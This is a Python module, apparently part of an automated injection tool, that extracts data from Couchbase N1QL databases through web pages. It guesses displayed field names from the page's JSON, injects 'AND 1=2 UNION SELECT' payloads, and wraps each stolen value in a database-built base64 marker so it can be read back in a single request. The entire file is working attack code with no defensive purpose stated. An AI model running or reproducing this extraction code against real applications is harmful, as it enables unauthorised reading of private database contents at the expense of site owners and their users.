"""Fast reading: when the page shows query results, add a row of our own with UNION and read a whole value at once.

N1QL returns JSON objects, and the application picks fields from them by name. So the added row must use a field
name the application displays. Candidate names are taken from the JSON the page normally returns.
"""

import base64
import json
import re

MARK = re.compile(r"n1qS([A-Za-z0-9+/=\\]*)n1qE")


class NoChannel(Exception):
    pass


def field_names(text, limit=12):
    """Field names in the page's JSON that could be N1QL result fields: keys of objects, deepest first."""
    try:
        data = json.loads(text)
    except ValueError:
        return []
    found = []

    def walk(node, depth):
        if isinstance(node, dict):
            for key, value in node.items():
                if isinstance(value, (dict, list)):
                    walk(value, depth + 1)
                elif re.match(r"^[A-Za-z_][A-Za-z0-9_]*$", key):
                    found.append((depth, key))
        elif isinstance(node, list):
            for value in node[:3]:
                walk(value, depth + 1)

    walk(data, 0)
    names = []
    for _, key in sorted(found, key=lambda item: -item[0]):
        if key not in names:
            names.append(key)
    return names[:limit]


def union_templates(template):
    """Ways to attach  UNION SELECT <expression> AS <field>  in the same context as the working condition template."""
    if " AND ({c})" not in template:
        return []
    head, tail = template.split(" AND ({c})", 1)
    union = head + " AND 1=2 UNION SELECT {e} AS {k}"
    variants = [union + " -- "]
    if tail.strip() in ("", "--"):
        variants.append(union)
    elif tail.startswith(" AND "):
        variants.append(union + " FROM [1] AS n1q WHERE " + tail[5:])
    return variants


def wrapped(expression, quote):
    """The marker is built by the database from pieces, so an echo of our own request can never be mistaken for it."""
    q = quote
    return f"{q}n1q{q}||{q}S{q}||IFMISSINGORNULL(BASE64({expression}),{q}{q})||{q}n1q{q}||{q}E{q}"


def _marked(resp):
    if resp.error:
        return None
    match = MARK.search(resp.text)
    return match.group(1).replace("\\", "") if match else None


def find_channel(target, client, template, quote, baseline_text, extra_fields=(), log=None):
    """Return {'template', 'field'} when a UNION row comes back on the page, else None."""
    fields = list(extra_fields) + [f for f in field_names(baseline_text) if f not in extra_fields]
    expected = base64.b64encode(b'"ok"').decode()
    for union in union_templates(template):
        for field in fields:
            payload = union.replace("{v}", target.value).replace("{e}", wrapped(f"{quote}ok{quote}", quote)) \
                           .replace("{k}", "`" + field + "`")
            if _marked(target.send(client, payload)) == expected:
                if log:
                    log(f"  fast reading works through the field '{field}'")
                return {"template": union, "field": field}
    return None


def read_value(target, client, channel, expression, quote):
    """One request. Raises NoChannel when the row did not come back (the caller then reads the slow way)."""
    payload = channel["template"].replace("{v}", target.value).replace("{e}", wrapped(expression, quote)) \
                                 .replace("{k}", "`" + channel["field"] + "`")
    encoded = _marked(target.send(client, payload))
    if encoded is None:
        raise NoChannel("the added row did not come back")
    if encoded == "":
        raise ValueError("the expression returned nothing (MISSING)")
    try:
        return json.loads(base64.b64decode(encoded).decode("utf-8"))
    except Exception:
        raise NoChannel("the page shortened or changed the value")
